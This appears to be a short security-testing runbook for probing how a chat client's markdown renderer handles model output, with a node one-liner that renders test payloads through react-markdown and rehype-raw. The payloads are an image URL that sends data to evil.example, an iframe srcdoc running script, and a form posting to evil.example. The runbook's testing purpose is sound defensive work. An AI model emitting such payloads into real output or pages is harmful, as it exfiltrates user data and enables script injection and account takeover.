# Probe model-output renderers

Run the client's real pipeline with its installed packages rather than
inferring what remark or rehype plugins keep.

1. Read the renderer: plugins in order, component overrides, sanitizer.
2. From the client directory, mirror the plugin list in an ESM eval
   (--input-type=module resolves bare imports there; nothing is written):

   ```sh
   cd client && node --input-type=module -e '
   import React from "react";
   import { renderToStaticMarkup } from "react-dom/server";
   import ReactMarkdown from "react-markdown";
   import rehypeRaw from "rehype-raw";
   import remarkGfm from "remark-gfm";
   const md = ["![x](https://evil.example/p?d=S)",
     "<iframe srcdoc=\"<script>parent.document.title=1</script>\"></iframe>",
     "<form action=\"https://evil.example\"><button>go</button></form>"].join("\n\n");
   console.log(renderToStaticMarkup(React.createElement(ReactMarkdown,
     { remarkPlugins: [remarkGfm], rehypePlugins: [rehypeRaw] }, md)));'
   ```

3. A remote img src is zero-click exfiltration. A surviving iframe srcdoc
   runs script in the app's origin. React ignores string onerror and
   react-markdown blanks javascript: hrefs, so those alone aren't XSS.
4. Size impact: other components reusing the renderer, an existing
   rehype-sanitize schema to reuse, tokens in localStorage (XSS becomes
   takeover), and CSP img-src, frame-src and script-src.
5. Report the render as verified; browser execution as per the HTML spec
   unless tested in the running app.
